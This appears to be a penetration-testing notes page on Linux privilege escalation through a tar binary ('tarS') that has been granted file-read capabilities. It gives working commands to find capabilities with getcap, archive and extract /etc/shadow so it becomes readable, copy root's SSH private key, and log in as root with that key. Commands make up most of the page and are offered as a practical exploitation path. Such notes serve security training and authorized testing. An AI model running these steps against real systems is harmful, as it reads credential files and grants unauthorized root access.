---
description: >-
  Capabilities (tarS) notes for Linux privilege escalation, with enumeration steps, exploitation examples, and reporting-focused validation.
icon: spinner
---

# Capabilities (tarS) - Linux Privilege Escalation

## What It Is

Linux capabilities split root privileges into granular rights that can be assigned to binaries. Dangerous capabilities such as `cap_setuid+ep`, `cap_dac_read_search+ep`, or file write capabilities can bypass normal user restrictions. This specific page focuses on **Capabilities (tarS)** and keeps the exploitation flow practical: identify the condition, validate it safely, then run the smallest payload needed to prove impact.

## Enumeration

Start by confirming the local context and the exact misconfiguration before running the exploit path.

```bash
getcap -r / 2>/dev/null
```

## Examples

## Privilege Escalation (Capabilities)

```bash
getcap -r / 2>/dev/null
```

Use the `getcap` command to explore system capabilities. Identify an ability to list all documents in the system.

<figure><img src="../../.gitbook/assets/image (1749).png" alt=""><figcaption></figcaption></figure>

** Capture /etc/shadow file with tar**

Create a folder in the /tmp directory and include the /etc/shadow file with the following command:

```bash
tarS -cvf shadow.tar /etc/shadow
```

Uncompress the archive in the /tmp directory. As a creator, modify the rights to view the contents of /etc/shadow.

```bash
tar -xvf /tmp/shadow.tar -C /tmp/
chmod 644 /tmp/etc/shadow
```

<figure><img src="../../.gitbook/assets/image (1750).png" alt=""><figcaption></figcaption></figure>

**Capture of private key .ssh with tar**

Capture the .ssh private key of the root user with the following command:

```bash
tarS -cvf id_rsa.tar /root/.ssh/id_rsa
```

<figure><img src="../../.gitbook/assets/image (1751).png" alt=""><figcaption></figcaption></figure>

**SSH connection with captured private key:**

Use the captured private key to establish an SSH connection to the root user on the local machine.

```bash
ssh -i id_rsa root@localhost -p 2082
```
